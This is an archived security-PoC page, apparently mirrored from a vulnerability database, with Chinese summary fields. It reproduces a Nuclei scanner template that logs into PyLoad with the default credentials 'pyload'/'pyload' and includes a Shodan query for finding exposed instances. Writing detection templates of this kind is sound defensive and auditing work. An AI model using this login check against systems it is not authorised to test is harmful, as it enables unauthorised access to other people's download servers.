---
title: 'pyload-default-login: PyLoad Default Login'
cve: ''
severity: 高危
type: ''
vendor: pyload
product: PyLoad
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pyload/pyload-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6Fxp9CBedIvHPCuqjp3i6zuhI9oWRUfep89W8EqxbqhbDG7LdPJaYVDddl6VG3hmhjN5D1E-YbDFXg
references:
- https://www.tenable.com/plugins/was/114979
- https://github.com/pyload/pyload
- https://docs.linuxserver.io/deprecated_images/docker-pyload/
- https://github.com/pyload/pyload/wiki/Configuration
- https://hub.docker.com/r/linuxserver/pyload
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pyload/pyload-default-login.yaml
- https://www.rapidseedbox.com/blog/pyload-ultimate-guide
- https://hub.docker.com/r/linuxserver/pyload-ng
- https://pyload.net/
---

# pyload-default-login: PyLoad Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6Fxp9CBedIvHPCuqjp3i6zuhI9oWRUfep89W8EqxbqhbDG7LdPJaYVDddl6VG3hmhjN5D1E-YbDFXg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PyLoad
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PyLoad Default Credentials were discovered.

## PoC

```yaml
id: pyload-default-login

info:
  name: PyLoad Default Login
  author: DhiyaneshDk
  severity: high
  description: |
    PyLoad Default Credentials were discovered.
  reference:
    - https://pypi.org/project/pyload-ng/#:~:text=Default%20username%3A%20pyload%20.,Default%20password%3A%20pyload%20.
  classification:
    cpe: cpe:2.3:a:pyload:pyload:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: pyload
    product: pyload
    shodan-query: html:"pyload"
  tags: default-login,pyload,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        do=login&username={{username}}&password={{password}}&submit=Login

    payloads:
      username:
        - pyload
      password:
        - pyload
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: pyload_session='
          - '/dashboard'
        condition: and

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100d001c6e783f1a1b033c722206b4c3c5bf4ef52054521ef4b81bd1e36846cbc06022100d2cf0fd9be8e6405e20c7e1be41b98cdc7c32ab50e4852aa4113baf22ac2dd57:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pyload-default-login-pyload-default-login.yaml`](../../pocs/2025/2025_pyload-default-login-pyload-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pyload/pyload-default-login.yaml
- https://www.tenable.com/plugins/was/114979
- https://github.com/pyload/pyload
- https://docs.linuxserver.io/deprecated_images/docker-pyload/
- https://github.com/pyload/pyload/wiki/Configuration
- https://hub.docker.com/r/linuxserver/pyload
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/pyload/pyload-default-login.yaml
- https://www.rapidseedbox.com/blog/pyload-ultimate-guide
- https://hub.docker.com/r/linuxserver/pyload-ng
- https://pyload.net/
